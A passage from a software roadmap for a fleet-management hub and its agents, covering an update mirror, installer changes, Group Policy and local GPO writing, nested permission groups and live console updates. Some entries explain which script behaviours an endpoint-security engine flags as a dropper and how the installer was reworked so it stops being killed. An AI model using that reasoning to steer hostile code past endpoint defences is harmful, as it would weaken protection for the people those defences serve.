  script uses the variable, because an older installer dies on a parameter it does not know.
- **Neither is needed by hand: the mirror follows the hub address.** With no
  `FLEETHUB_MIRROR_URL`, both installers use `<hub>/api/agent/dist` for the hub they already
  know -- `-HubUrl` / `--hub`, else the `FLEETHUB_HUB` a previous install left (the machine
  environment on Windows, `/etc/fleethub/agent.env` on Linux, read and never sourced). The first
  cut asked a technician for a URL nobody had seen, so a hand-run install behind the firewall
  failed as before. Rejected: the agent's compiled-in default hub, a placeholder in this repo.
- **Measured: 437 MB** on 2026-11-26 (Windows 3.50.0 and beta 3.53.0, Linux 0.5.0 and beta 0.4.1,
  three installers, PawnIO), synced in 85 s with every real signature verified. The docs say
  about 450 MB.
- Not rate limited per client: every PC behind an office NAT shares an address. SECURITY.MD
  says to limit bandwidth at the proxy.

Tests: `tests/test_release_mirror.py` (new; sync against a fake GitHub, refusals, carry-over,
pins, PawnIO, the routes, the agent listener), plus mirror cases in `test_windows_installer.py`
(PowerShell 5.1 and 7), `test_linux_installer.py` and `test_onboarding_web.py`.

### Built · hub 1.193.0 -- the installer runs in the onboarding process

Found on FIND1136, 2026-11-26, with hub 1.192.0 serving everything correctly: through
`Invoke-Command`, onboarding printed *Installing the FleetHub agent* and nothing more. No agent,
no red line, and a `FleetHub-Onboard-*` folder holding an intact `agent-install.ps1` left
behind each time -- the script always deletes that folder, so its process had been killed.
Kaspersky Endpoint Security logged event 4662 against `onboard.ps1` at both times. The step it
stopped was `powershell.exe -ExecutionPolicy RemoteSigned -File <installer>` straight after
downloading that installer: to a behaviour engine, a script that fetches a script and starts a
new PowerShell on it is a dropper.

- **`onboard.ps1` calls the installer with `&`, in its own process.** `exit 1` from the
  installer's `Die` ends only the installer and sets `LASTEXITCODE`; a thrown error reaches the
  script's catch; the output reaches a remote session directly. The `Unblock-File` went too:
  `Invoke-WebRequest` leaves no download mark, and stripping one from a fresh download is
  another pattern these engines watch.
- **`agent-install.ps1` ends with `exit 0`.** In-process, a finished install would otherwise
  leave `LASTEXITCODE` at the last native command's -- `sc.exe start` is non-zero on a slow
  service, which the installer only warns about -- and a good install would read as failed.
  Old hubs, which still start a second PowerShell, see the same exit code as before.
- Rejected: a Kaspersky exclusion for the hub and `C:\ProgramData\FleetHub-Onboard-*`. It
  works, but every site with a behaviour engine would need its own, and the next engine would
  fail the same silent way. Rejected: running the installer text from memory, which is what
  Kaspersky blocked on the first launcher (#29).

Tests: `tests/test_onboard_inprocess.py` (new) lifts the invocation block out of the template
and runs it under PowerShell 5.1 and 7 against stub installers that `Die`, finish after a failed
native command, and throw; `test_agent_service_name.py` now checks the call it orders against
actually exists.

### Built (unreleased) · Windows agent 3.55.0 -- the agent installs PawnIO

With the installer running in-process, onboarding on a PC with an endpoint-security behaviour
engine got one step further and was killed at *Installing PawnIO driver* instead -- silently
again, with the `FleetHub-PawnIO-*` folder left behind that the installer's own `finally`
always deletes. The pattern is the same one: a freshly downloaded script fetching an exe and
starting it. Run by hand from a remote session, the same file installed fine.

- **`Telemetry/PawnIoInstaller.cs`: the service installs a missing driver.** GitHub first, then
  the hub's mirror by the pinned hash (`UpdateMirror`, exactly as a self-update), re-hashed from
  disk while a handle that refuses writers is held, run with `-install -silent`, killed after
  three minutes. Retried every six hours on the inventory loop, so a PC that never got the
  driver -- a failed download, a moved pin, an AV kill -- now heals without a visit. On success
  `SensorReader` reopens LibreHardwareMonitor, which only looks for the driver when it opens.
- **`agent-install.ps1` decides after the agent is fetched.** Its PawnIO step moved behind
  *Fetching agent binary* and runs only when the agent is older than `$MinPawnIoAgent`
  (3.55.0) or its version cannot be read. A first install always takes the stable agent, so the
  installer keeps launching PawnIO until 3.55.0 is stable and stops on its own after that -- no
  second installer change, and no window in which a fresh PC gets neither.
- **The pin now has three copies**: `$PawnIoSha256`, `release_mirror.PAWNIO_SHA256` and
  `PawnIoInstaller.Sha256`. `tests/test_release_mirror.py` fails if any differ.
- Rejected: dropping the installer's step outright (every fresh PC would go without sensors
  until 3.55.0 is stable); a scheduled task or temporary service to start the setup (persistence
  patterns, watched harder than a download); an antivirus exclusion per site (see above).

**Found while building it:** the same engine's signature update of 2026-11-27 began flagging
`agent-install.ps1` and `onboard.ps1` themselves, on disk, as a PowerShell downloader -- a
static detection that removes the files before anything runs. This change does not address
that. It needs a false-positive report to the vendor with the files' hashes; reshaping the
scripts to slip past a signature was rejected, because the next update catches it and it is
the wrong thing for an open-source installer to do.

### Phase 2 · Windows agent MINOR -- updates fall back to the hub

- **The source is decided per file, not per attempt.** GitHub first for each file (manifest,
  `.sig`, binary), then the mirror. A site that allows `raw.githubusercontent.com` but blocks the
  release download host still updates. Each file is verified exactly as today whichever source
  served it, and a file that fails verification from both is refused.
- **Fall back on any failure to get a verified file**: DNS, connect, TLS (an inspecting proxy),
  timeout, an HTTP error (a block page), a bad signature. Narrowing this to "connection refused"
  was considered and rejected: firewalls fail in all of these ways, and nothing is gained by
  being picky, since the mirror's copy is checked just as strictly.
- **A short connect timeout on the GitHub attempt** (about 10 s). A firewall that drops packets
  instead of refusing would otherwise stall every 15-minute check for the default 100 s.
- **The update check reports which source served it** in the heartbeat, so the console can show
  "updating through the hub" and a blocked site becomes visible instead of silent.
- **This one is not gated by the hub**, so no `MIN_*` constant is needed, but it gets a MINOR
  release anyway: it changes where the fleet gets its code from.
- **The bootstrap problem.** Agents already on blocked PCs don't have this code and can't
  update to it. They need one push through the command channel: a fleet script that downloads
  `agent-install.ps1` from the hub mirror and runs it with `FLEETHUB_MIRROR_URL` set (hub 1.192.0
  already lets the installer take every file from the hub). Write it as a script in
  the Scripts library and document it, and don't depend on operators finding it. After that one
  run, those PCs update normally.
- ~~**PawnIO.**~~ Done in phase 1 (hub 1.192.0), see above.

### Phase 3 · Linux agent MINOR -- the same fallback

Same rules as phase 2, in `agent-linux/src/FleetHubAgent/Update/SelfUpdater.cs`, which already
splits manifest and binary downloads (`_http` / `_download`). The Android agent is out of scope:
it does not self-update from these manifests.

### Built (unreleased) · Windows agent 3.54.0 + Linux agent 0.6.0 -- phases 2 and 3

Built as planned above, with these differences:
- **One linked file, `agent-shared/UpdateMirror.cs`,** holds where to look, in which order, and
  what counts as a verified file, for both agents -- the UpdatePins.cs reasoning: a fallback
  that behaved differently on one train would be a fleet that updates through the hub on one and
  silently not on the other. Each agent keeps its own clients, logging and swap.
- **The hub address is the agent's own `HubBase`**, the path under it compiled in
  (`/api/agent/dist/repo/<the compiled-in url's path under raw.githubusercontent.com/<repo>/main/>`),
  and the binary is fetched by the signed sha256. An env override pointing at a test server gets
  no fallback, which is what a test wants.
- **The Windows agent's binary download got its own client and a 15-minute budget**, as the
  Linux agent's already had. The 30-second manifest timeout capped an 80 MB download, which a
  mirror reached over a WAN link would hit. Both agents' clients have a 10-second connect timeout.
- **"Which source served it" goes to the agent's log, not the heartbeat.** The log line is
  written once per change of source. A heartbeat field would need a column, a console surface
  and a hub release of its own for something the Onboarding page's mirror card and the agent
  log already answer between them; it stays open below if blocked sites turn out to be common.
- **The catch-up is a documented script, not a seeded Scripts-library entry** (docs/installation.md,
  *PCs already stuck on an older agent*). Seeding would write into every hub's database a
  SYSTEM-privileged script with that hub's address baked in, and an operator still has to choose
  the PCs. The script hands the install to a one-shot SYSTEM scheduled task (`systemd-run` on
  Linux), because the installer stops the agent service, which would otherwise end the script
  the agent is running. It keeps the PC's enrollment and hub address.
- No hub change: the agents use the hub 1.192.0 routes as they are, and against an older hub the
  second source answers 404 and nothing else changes.

Tests: `UpdateMirrorTests` in both agents' test projects (the compiled-in urls all have a hub
copy at the hub's path; fallback on a network error, a timeout and a bad signature; a manifest and
its signature never from two sources; a binary only under the signed hash; a stopping host does
not fall through to the hub).

### Release order

Hub first (phase 1, its own `HUB_VERSION` and release notes), confirmed on the test hub. Then the
Windows agent on beta, confirmed on a beta PC **behind the same firewall as FSUP1109**, then
stable. Then Linux. The reverse order would leave agents falling back to a hub that answers 404.

### Rejected

- **A per-machine firewall exception for GitHub as the only answer.** It is the right fix where
  the network team agrees, and the docs will say so, but it needs four hostnames on every PC at
  every site. GitHub's download hosts have changed before (`release-assets.githubusercontent.com`
  arrived in 2025), so the exception breaks silently when GitHub moves.
- **Hub only, never GitHub.** Simpler, and it removes the 15-minute GitHub attempt from blocked
  PCs. But it makes every agent update depend on the hub's own GitHub access and its disk, and a
  hub restored from an old backup would hold the fleet back. A per-hub setting "hub first" may
  come later if the GitHub attempt on blocked PCs proves to be noise.
- **The hub sending a download URL in a heartbeat.** This is exactly what #21 refuses: it would
  make the hub the trust root. The fallback path is compiled in and the base is local config.
- **Re-signing on the hub.** The offline key must stay offline. A mirror that only copies signed
  files needs no key.
- **Proxy support in the agent** (a configured HTTP proxy for SYSTEM). It solves the sites that
  have a proxy, not the ones that simply block, and it puts proxy credentials on every PC.
- **CredSSP for `Invoke-Command`.** It leaves the operator's credentials on the remote PC to get
  around the double hop. It fixes onboarding only, and never updates.

### Not done

- **Cutting the releases** -- Windows 3.54.0 and Linux 0.6.0 -- with `release.ps1 -Channel beta`,
  after hub 1.192.0 is on the test hub. That needs the signing key, so it is owed locally. Until
  then, a PC that cannot reach GitHub onboards but stays on the version it was installed with.
- **The update source in the heartbeat**, shown on the machine page, if blocked sites turn out
  to be common enough that the agent log is not where an operator would look.
- **Moving the PawnIO pin** when LibreHardwareMonitor ships a new PawnIO: check the file, then
  change `$PawnIoSha256` and `release_mirror.PAWNIO_SHA256` together. Until then, the mirror keeps
  serving the pinned copy, and an install from GitHub alone installs without sensors.

---

## 🚧 32. Nested groups, the PC tree, and Group Policy   ·   **hub 1.159.0** + Windows agent (next MINOR after 3.47.0, unreleased)   ·   `permissions.py`, `pc_tree.py` / `pc_tree_web.py`, `gpo.py` / `gpo_web.py`, agent `GroupPolicy/`

Asked for by the owner on 2026-10-20, with a screenshot of ADUC (`ccmf.com.py` →
FILADELFIA → Usuarios → Cajas → RDP): "make the permission groups nested within other
groups, for users and PCs ... a Group Policy Manager like Windows has for the computers ...
browsable and inheriting like Active Directory Users and Computers". Split in two on purpose:
the trees are hub-only and change nothing on an agent; Group Policy needs an agent MINOR.

### Built · hub 1.159.0 -- the trees

- **Permission groups nest.** `permission_groups.parent_id` (ALTER-if-missing; every existing
  group stays top level, so nobody's access moved on upgrade). A member of a subgroup holds the
  subgroup's grants **plus every ancestor's**; resolved once per cache build
  (`_resolve_inheritance`) and joined into the member's group list by `_with_ancestors`, so
  `Access`, `effective_permissions` callers, sharing and recordings needed no change. Inherited
  grants are stored BESIDE the own fields (`inherited_capabilities`, `inherited_machines`,
  `inherited_all`), never merged into them -- the editor saves own fields only, so a group moved
  out from under its parent cannot keep the parent's grants. Depth cap 8; cycles, self-parent
  and over-deep moves refused at write; a hand-made cycle inherits NOTHING (fail closed). A
  group with subgroups cannot be deleted (409, naming them). `invites._check_creator_ceiling`
  checks `effective_grant`, inheritance included. `members_of_machine` counts inherited scope.
- **The PC tree** (`/pc-tree`, `manage_pc_tree`). Two halves: the AD OU tree, derived on read
  from `machine_info.ad_ou` and narrowed to the caller's scope (an OU with none of your PCs is
  not disclosed); and hub **folders** (`pc_folders`, `pc_folder_machines`), nested, a PC in at
  most one. Filing is a grant -- a folder can be a permission scope -- so the filer must hold
  every PC filed, and every PC under a folder being moved.
- **`folder` scope mode** for permission groups and a **`folder` target selector** for rules,
  watchdogs and device groups, both through `pc_tree.machines_in_folders` (subtree included by
  default). Every tree write invalidates the permissions cache in the model, and the web layer
  re-points live sockets through the same hook an AD sync uses.
- **Hub 1.162.0 — a rule can file PCs** (`move_to_folder` action): into a folder, or with
  `folder_id: null` out of every folder. It is gated like filing by hand, because it is the same
  grant. The author needs `manage_pc_tree`, checked in `validate_actions` so a message's
  follow-up is covered, and the gate **fails closed** for callers that never pass it, the AI
  drafter included. The machine is already inside the author's scope via `scoped_targets`. A
  PC already in place is not refiled; a fire that did move one is audited as `pc_folder.file` (as
  filing by hand is) and re-points live sockets; and
  `rules_using_folder` now counts action references, so a folder a rule files into cannot be
  deleted.
  *Rejected:* the command kill switch (nothing is sent to a PC; the capability is the fence),
  a "move to device group" twin (a group is a filter, not a container), and writing to AD (the
  OU half is AD's, read-only by design).
- **Fixed in passing:** the rules `ad_ou` selector was a lowercase string `endswith`, so
  `OU=Cajas` reached `OU=NoCajas` -- the exact bug noted for permission scope under #4. It now
  uses `directory.ou_contains`, the same component-wise test permissions use.

**Rejected:**
- *A child narrowing its parent* (intersection) -- `effective_permissions` already rejects
  intersection because adding someone to a group would then depend on every other group.
  A child only adds.
- *A separate "user OU" container object* -- a group with no grants already is one.
- *Re-parenting or cascading on delete* -- both are silent grant changes. Refused instead.
- *Several folders per PC* -- "which folder is this PC in?" would become a list, and a
  folder-scoped grant would depend on every folder a PC was ever dropped into.
- *Editing AD OUs from the hub* -- AD is the source of truth for that half; two trees that
  disagree about where a PC is would be worse than one read-only one.
- *Nesting DEVICE groups* -- still the 1.114.0 reasoning: folders give the tree, and a device
  group may now include a folder selector, which is not nesting.
- *Reusing `manage_device_groups`* for filing -- a folder is a scope, a device group is not.

### Built · hub 1.159.0 + agent (unreleased) -- Group Policy

- **The model is Windows' on purpose** (`gpo.py`): policy objects linked to tree nodes -- every
  PC, an AD OU (keyed by normalised DN), a hub folder. Processing order is every PC -> AD
  domain -> OUs top-down -> hub folders top-down, last wins; link order 1 wins within a node;
  Block inheritance drops non-enforced links from above; enforced links ignore blocks and the
  HIGHER enforced link wins. Folders come after AD: the hub's own, more specific statement.
  `rsop()` is the single resolver; the page's resultant-set view asks it rather than
  re-deriving precedence in JS.
- **Agent settings** (`agent=True` settings) merge into the heartbeat `config` block per PC,
  with the overrides folded into `config_version` -- so they work on every agent in the field.
  Values go through `settings.coerce_and_validate`, so bounds are the settings page's.
- **Registry values** under `HKLM\\SOFTWARE\\Policies` only (WindowsUpdate and FleetHub's own key
  refused), checked by the hub AND by the agent (`PolicyAllowList.cs`). Delivered as
  `gpo_document`/`gpo_version` on the watchdog pattern: presence of `gpo_version` is the
  capability, recorded in `machine_gpo_agent` so the console can say "agent too old" instead of
  "pending"; an empty document is always sent. `GroupPolicyRunner` keeps a registry marker
  (`HKLM\\SOFTWARE\\FleetHub\\GroupPolicy`) plus the last value written: an existing value it did
  not write is `managed_elsewhere` and untouched; a value it wrote that something else changed
  is let go; a deleted one is put back; removal deletes only what still holds our value. Marker
  first on write, value first on removal. A lost state file waits for the hub rather than
  stripping every value at boot. States ride the heartbeat with ack-after-success
  (`GroupPolicyReporter`), unlike the watchdog reporter.
- **Scripts** run once per (PC, script, body hash) via `run_script`, issued as `gpo:<id>`, from a
  60-second hub scheduler over ONLINE PCs, at most 50 per tick; an expired command retries up
  to 3 times. Only `{{sys.machine}}` is offered; anything else skips with a reason.
- **Gates** (`gpo_web.py`): `view` reads, `manage_group_policy` writes, plus `issue_commands`
  for anything touching scripts. Every write's reach must be in the writer's scope -- a node's
  PCs, or every PC under every node a policy is linked to (`machines_linked`, a deliberate
  superset so re-enabling a policy is covered). Links persist `author_scope`, re-stamped on edit.
- Delete guards: a folder with policy links, and a script a policy runs, cannot be deleted.
  Agent self-uninstall and `agent-install.ps1 -Uninstall` remove the values the agent wrote.

**Rejected:** an ADMX parser (large; the raw value is what every template resolves to); authoring
real Windows GPOs (SYSVOL is not ours, the agent is not assumed domain-joined); arbitrary
registry paths (HKLM is the trust root); HKCU (hives load only at sign-in); a `MIN_GPO_AGENT`
constant (presence of `gpo_version` is the capability, the watchdog precedent -- and the agent
half ships unreleased, so there is no minor yet); scripts "last wins" (two policies asking for
two scripts both mean it); a per-node settings layer separate from policy objects (one
precedence rule, not two).

**Owed:** the agent half needs the next agent MINOR (release.ps1), deployed after the hub, and a
first contact on a real Windows PC -- see *Owed locally*.

### Built · hub 1.172.0 + agent (unreleased) -- Administrative Templates (gpedit's editor, phase 1)

Asked for by the owner on 2026-10-29: "the Local Group Policy Editor integrated in the FleetHub,
and manage the policies from there". Planned as four phases, each its own PR into `beta`, in
this order because each makes the next cheap: (1) the ADMX editor; (2) the agent writes the
PC's **local GPO** (`Machine\Registry.pol` + `gpt.ini`) instead of the registry, so `gpedit.msc`
on the PC shows FleetHub's settings and a domain GPO still wins over it; (3) **User
Configuration**, through `User\Registry.pol`, which Windows applies to every user at sign-in --
the hive-loading problem that rejected HKCU above disappears; (4) **Security settings**
(password and lockout policy, user rights, audit policy) through `secedit`/`auditpol`, under a
new `manage_security_policy` capability, restoring each setting's prior value on unlink.
Phase 1 is built:

- **Templates come from the PCs** (`admx.py` / `admx_web.py`). The agent sends the hash of its
  `PolicyDefinitions` (`.admx` + `en-US`/`de-DE`/`es-ES` `.adml`) as `admx_hash` on every
  heartbeat; the hub answers `admx_wanted` to ONE PC per unknown hash (a 15-minute claim), and
  that PC uploads the zip from its policy loop; an upload from any PC not holding that claim is
  refused unread (review on #191). The hub recomputes the hash from the bytes and
  refuses a mismatch, refuses any entry that is not a bare template name, caps sizes, and refuses
  XML with a DTD. One parsed catalogue per Windows build, gzip JSON under `LOG_DIR/admx`, at
  most 32: the oldest set no PC reports makes room, and the picker lists only reported sets.
- **A template setting compiles to raw values at save time** (`admx.compile_policy`), validated
  by the same allow-list as typed values and stored beside the setting. The heartbeat and the
  agent never see a template: no agent change was needed to APPLY them, only to send them.
- **Last-wins per setting, replacing it whole** (`gpo._merge_admx`): a nearer policy's Disabled
  drops the farther Enabled's option values instead of leaving them behind.
- One registry value set twice in one policy -- typed and by a template, or by two templates --
  is refused at save.

**Not yet, and why:** settings writing outside `SOFTWARE\Policies` (385 of 3,557 on Windows 11)
and QWORD settings are listed greyed; User Configuration is greyed until phase 3; a Disabled
setting's `delete` values are left out until phase 2 gives the agent Registry.pol's `**del.`
(done in hub 1.173.0, below).

**Rejected:** templates bundled in `hub/` (stale on release day, megabytes in every
self-update); operator uploads of `PolicyDefinitions` (the owner chose the PCs' own set,
2026-10-29 -- and a PC's own templates are by definition the ones that match what it reads);
parsing in the browser (two implementations of "what does Enabled write" would drift); `admx`
values resolved at heartbeat time (a deleted catalogue would change PCs); letting a template
value win silently over a typed one in the same policy (no answer an operator could predict).

### Built · hub 1.173.0 + agent (unreleased, 3.49.0) -- the local GPO (gpedit's editor, phase 2)

**Reverses one rejection above, on purpose.** "Authoring real Windows GPOs" was rejected because
SYSVOL is not ours and the agent is not assumed domain-joined. The local GPO is neither: it is
the PC's own `C:\Windows\System32\GroupPolicy`, which exists on every Windows PC, domain or
not, and is exactly what `gpedit.msc` edits. Writing it is what makes FleetHub's settings show up
in the tools an administrator at the PC reaches for -- before this, `gpedit.msc` said *Not
configured* over a value that was in force.

- **The agent writes `Machine\Registry.pol`, Windows writes the registry**
  (`RegistryPolFile.cs`, `LocalGroupPolicy.cs`). PReg v1, parsed strictly: a file that does not
  parse is refused, never salvaged. Every entry the agent did not write goes back out with its
  original bytes, so gpedit's `**del.`/`**delvals.`, binary and QWORD entries survive. Each save
  bumps the machine half of `gpt.ini`'s `Version` and lists the registry extension pair in
  `gPCMachineExtensionNames`, then calls `RefreshPolicyEx` -- without both, the Group Policy
  service skips the change.
- **Two places to read** (`GroupPolicyRunner.cs`): the file says what local policy says, the
  registry what is in force. Not on the marker but in the file is gpedit's, and left alone;
  ours but changed in the file is let go; ours but removed from the file is put back. A domain
  GPO overriding our value is reported `managed_elsewhere` and NOT let go: the value stays in the
  local GPO and wins again if the domain policy goes. The registry is only believed five
  minutes after the last refresh, because a refresh is asynchronous.
- **A gpedit save mid-pass loses the pass, not the marker.** `Save` writes only if the file
  still hashes as loaded; released entries leave the marker only after a successful save.
- **Disabled deletes** (hub `REG_DELETE`): a Disabled template's deletes are `delete` rows, merged
  last-wins by id like values, written as `**del.Name`. Sent only to agents reporting `lgpo` in
  `gpo_features`, so an older agent's document never moves over rows it cannot apply.
- **Migration**: a marked value missing from the file but holding its written data in the
  registry is an older agent's direct write -- moved into the file if wanted, deleted from the
  registry directly if not (no GPO entry would ever remove it).
- **Not in force**: a value in the file that the registry lacks after settling is an `error`
  (local policy processing switched off, typically), and forces at most one refresh an hour.
- `gpo_features: ["lgpo"]` on the heartbeat, stored in `machine_gpo_agent.features` and written
  only when it changes; the resultant set says per PC which way the values go.
- Uninstall: `GroupPolicyRunner.Release` retries a racing gpedit save rather than dropping the
  marker over values still in the file; `agent-install.ps1 -Uninstall` carries a small PReg
  editor of its own that removes only marked entries and leaves a file it cannot read alone.

**Rejected:** writing both the registry and the file (two writers of one value, and gpedit
would still show the file's answer); keeping the marker inside `Registry.pol` (gpedit rewrites
the file and would drop it); refreshing synchronously (`RefreshPolicyEx` has no documented
synchronous mode; the settle window is honest about that); a forced refresh after every save
(it re-runs every extension of every GPO -- the version bump is enough for a plain one);
`**delvals.` for list settings (it deletes every value in the key, including ones FleetHub does
not own).

### Built · hub 1.174.0 + agent (unreleased, 3.49.0) -- User Configuration (gpedit's editor, phase 3)

**Reverses the HKCU rejection above, on purpose**, and phase 2 is why it can: per-user hives are
loaded only while somebody is signed in, which is what made "applies when Ana next logs on" a
promise the agent could not keep. It no longer has to. The agent writes the local GPO's
`User\Registry.pol`, and Windows applies it to every user at sign-in -- no hive is ever loaded.

- **A row's `class`** (`machine` | `user`, `gpo.CLASS_*`). Absent means machine, so every stored
  row, every machine id (`setting_id` hashes `user|path|name` for user rows only) and every
  document an older agent is sent are byte-for-byte what they were. Typed rows pick HKLM/HKCU
  (or say it with a `HKCU\` prefix, which may not contradict the picker); a template's class
  decides, and one gpedit lists in both halves is set per half -- two settings, merged
  last-wins per (half, setting).
- **Sent only to agents reporting `user`** in `gpo_features` (`resolve_for`). Agent 3.48 parses a
  row with an unknown field as machine, so a user row it were sent would land in HKLM; the
  resultant set says *Needs agent 3.49* instead of *Waiting*. The agent itself drops a row whose
  class it does not know.
- **Agent: two halves, one rulebook** (`GroupPolicyRunner` scopes). Its own file, marker value
  (`WrittenUser`, so a 3.48 agent never reads a user entry as one of its own and drops it) and
  written-record keys (`user:` prefix; machine keys unchanged so 3.48's state file still reads).
  User rows are persisted in their own `UserValues` list too: 3.48 reads `Values` with no notion
  of class and applies it on its first pass after a start, so a pin lowered back to 3.48 would
  otherwise turn every User Configuration value into Computer policy until the hub resent the
  document (found by the phase 3 review).
  A PC that sets no User Configuration never reads `User\Registry.pol` at all.
- **No registry judgement for the User half**: a user value is in force in whichever hive is
  loaded, not anywhere a service can read. So no "set by something else" check against the
  registry, no domain-override report and no repair; the file is taken at its word. No refresh
  either -- `RefreshPolicyEx` for a user half refreshes the calling user, which is SYSTEM.
- **gpt.ini**: the user half bumps the high word and lists
  `[{35378EAC-...}{D02B1F73-...}]` in `gPCUserExtensionNames`. Reading this machine's real
  gpedit-written `gpt.ini` showed phase 2's computer pair used `{0F6B957E-...}`, a user-side tool
  GUID; corrected to `{D02B1F72-...}` before 3.49 shipped (Windows runs the extension by its
  first GUID, so it would have applied, but gpresult and GPMC read the tool GUID).
- The uninstall script cleans both halves; gpt.ini is bumped before each file, as the agent does.

**Rejected:** MLGPO (per-user and per-group local GPOs, `GroupPolicyUsers\<SID>`) -- a second
targeting model beside the PC tree, for a need nobody has stated; loading each profile's
`NTUSER.DAT` to write HKCU directly (a hive in use cannot be loaded, and it is exactly the
tattooing the policy tree exists to avoid); a `user:` prefix inside the existing marker value (3.48
would drop every such entry as not its own); sending user rows to every agent and letting old
ones ignore them (3.48 ignores the `class` field, not the row).

---

## ✅ Live console -- every page updates without a refresh   ·   hub 1.156.0

Asked for by the owner on 2026-10-19: "it updates real time without me having to refresh the
page ... with all values visible on screen". Before this, two pages listened to the socket
(the machine page for `new_temp`, the tickets list), five polled every 30 seconds, and every
other page was fresh at load and stale from then on. Nothing at all told a page that a
machine had gone **offline**: status is derived on read, so no write ever happened at that
moment for anything to push.

**The design: notify, then refetch through the gated route.** `changes.py` (Flask-free)
coalesces `(topic, machine)` marks and pushes them as one `changes` event per ~750 ms flush.
`app.py` marks from five places:
- **One `after_request` hook** marks every 2xx write under `/api/`. The topic comes from the
  blueprint (`changes.BLUEPRINT_TOPICS`), the machine from the URL or, for an agent's write,
  from its bearer token (`auth_helpers.bearer_agent` sets `g.agent_machine`). Streams are
  excluded by URL rule (`UNMARKED_RULES`): terminal output, remote signalling, upload chunks.
  `/api/report` is excluded too, because it is already `new_temp`.
- **The heartbeat** marks only the change-only blocks it actually carried
  (`changes.heartbeat_topics`), so an idle heartbeat marks nothing.
- **Background writers** mark where they write: the deploy, patch, firmware and wake
  schedulers, the sweeps, AD sync and the rule evaluator.
- **`status_watcher`**, every 5 s, compares each machine's derived status with its last answer
  and marks `status` on a transition. It also compares a one-row signature of the `alerts`
  table, so all of that table's dozen writers are covered without a mark at each one.
- **`fleet.audit`** marks `audit` or `audit_security` (by the row's level) after every row it
  commits, through a listener app.py installs (hub 1.171.1). Until then the Audit Log watched
  `'*'` and rebuilt itself on every fleet notice -- every ~5 s on a busy hub, `status` alone
  ticking that often -- which collapsed every Details row the reader had open. The page now
  also keeps the ids of open rows across a re-read. Rejected: pausing the re-read while any
  row is open, which leaves a page that looks live and is not; and marking from the
  after-request hook, which never sees what a scheduler or sweep audits. Security rows get
  their own topic because the notice's timing alone tells a reader when somebody signed in.

Rooms decide the audience: a machine's notice goes to `fleet:all` plus `machine:<name>`, a
fleet-wide one to `viewers:all`. Either way it is delivered once per listener.
`tests/test_changes.py` fails when a blueprint with a write has no topic, which is how a
future feature area would otherwise go un-live without anyone noticing.

**Client:** `static/js/fleet-live.js`. The shell document owns **one socket per tab** and
framed pages subscribe through `window.parent.FleetLive`, unsubscribing on `pagehide`.
`FleetLive.watch(topics, refresh, opts)` throttles each refresh (leading + trailing, never
concurrent) and pauses it while the tab is hidden. It also defers the refresh while a
`<dialog>` is open or the page's `busy()` says an edit is in progress (Settings' `dirty` map,
the rule and policy editors, staged firmware edits, the wipe panel). Since hub 1.174.1 it also
defers while a `<select>` or date/time input has focus and was used in the last 30 s: a native
list closes when its element is replaced, and the DOM has no "open" state to ask. Rejected:
any focused field, which would stall every page whose search box keeps the cursor. Pages with
a poll of their own must redraw only what the poll fetched (Backups redrew its whole tab
every 4 s while a run was in progress, closing every dropdown on it). Every watcher re-runs on
reconnect, and a 30 s fallback tick stands in while the socket is down. The ticker re-renders
`[data-ago-at]` elements every 10 s, so relative times keep counting. On a `permissions` or
`settings` notice the shell re-reads its own nav and swaps it in if the links differ.

**A permission change ends every live socket, server-side** (`_drop_live_sockets`), and so
does an AD sync that moved a machine between OUs. Stock tabs reconnect at once and go back
through `handle_socket_connect`, so rooms are re-resolved and a revocation reaches live
telemetry without a reload. That closes the gap noted there. The first version only asked the
browser to reconnect, and review (PR #158) pointed out that a client ignoring the notice would
keep its rooms. Re-diffing each socket's rooms (sid -> user) was rejected: it would be a second
copy of the scope logic, for a rare event where a blunt reconnect is already correct.

**Admin-only topics go to capability rooms** (hub 1.156.3, chosen by the owner after review on
PR #158). A notice carries no data, but for some topics its timing alone is administrative:
before this, a view-only operator could see exactly when API tokens were minted or users
edited. `changes.TOPIC_CAPABILITIES` maps each such topic to the capability its read routes
require. Every socket joins a `cap:<capability>` room per capability it holds, and those topics
go only there, without a machine name. Scope and capability are two axes, and intersecting them
would need a room per capability per machine; the page re-reads through its gated route anyway.
Topics that view-only pages still read (alerts, firmware, events, tickets...) stay ungated, so
those pages keep updating for everyone allowed to see them. *Rejected:* documenting the
exposure and accepting it (the reviewer's alternative; the owner chose to close it), and a
per-socket permission check on every emit (exact, but it puts scope logic in the hot path).
Accepted costs: a sidebar without `manage_settings` no longer refreshes on a settings change,
and a view-only operator's own paired-device list no longer follows a pairing made in another
tab. Both catch up on the next reconnect or visit.

*Rejected:*
- **Pushing the changed data.** Rooms are fixed at connect time, so a payload would need a
  per-listener permission check on every write. One mistake there leaks a machine to somebody
  scoped away from it. tickets_web.py made the same call (roadmap #31).
- **A socket per page.** Polling-only Socket.IO holds a waitress thread per open socket. One
  per tab is fewer than before, when the Dashboard and machine page each opened their own.
- **Shorter polling.** The load scales with tabs x pages x rate, and nearly every poll answers
  "nothing changed".
- **WebSockets.** Waitress cannot serve them.
- **Reloading the shell on a permission change.** It would drop the persistent Remote frame
  and any live session in it, over a sidebar link.

**Not live, deliberately:** the Files browser, where a refresh would throw away the folder
you navigated to, and the Remote picker dialog. Both fetch when opened. The topbar's version
badges change only through a hub update, which restarts the hub and the socket anyway.

**Owed in a browser:** two tabs side by side against a real hub. Change a setting, dismiss an
alert and reply to a ticket in one, and watch the other follow. Stop an agent and watch its
machine page flip to "Last seen" without a reload. Confirm the Network panel shows one
`socket.io` polling stream per tab, not per frame.

---

## ✅ 6. History page

Done. Per-machine multi-panel dashboard (Komodo-style): CPU load, memory (with total RAM
shown and used/total GB on hover), disk usage, disk read/write, network in/out, GPU
temp/load, fan speed, CPU/GPU package power, temperature. Backed by typed `readings`
columns, a multi-metric history endpoint, and per-metric collection toggles in Settings.

**Fan speed and package power (2026-08-03)** — `fan_rpm`, `cpu_power_w` and `gpu_power_w`
are collected by `SensorReader.cs`, stored as their own `readings` columns, charted beside
the rest and shown as live cards. Fans are paired with their control sensor so a panel
reads RPM rather than a percentage of an unknown maximum, and power takes the largest
package sensor rather than summing rails that overlap. Their toggles
(`metrics.collect_fans`, `metrics.collect_power`) govern what enters HISTORY only — the
live cards are unaffected, because a machine's current fan speed is state in the same
sense its storage cards are.

**Throughput panels auto-scale (hub 1.31.0)** — network in/out and disk read/write are
stored in B/s and rendered through `formatRate()`, so each axis tick and tooltip picks its
own KB/MB/GB. A fixed `B/s` axis made a 400 MB/s NVMe an unreadable nine-digit tick and an
idle NIC a flat line on the floor. **Network is charted in BITS as of hub 1.82.1** — the
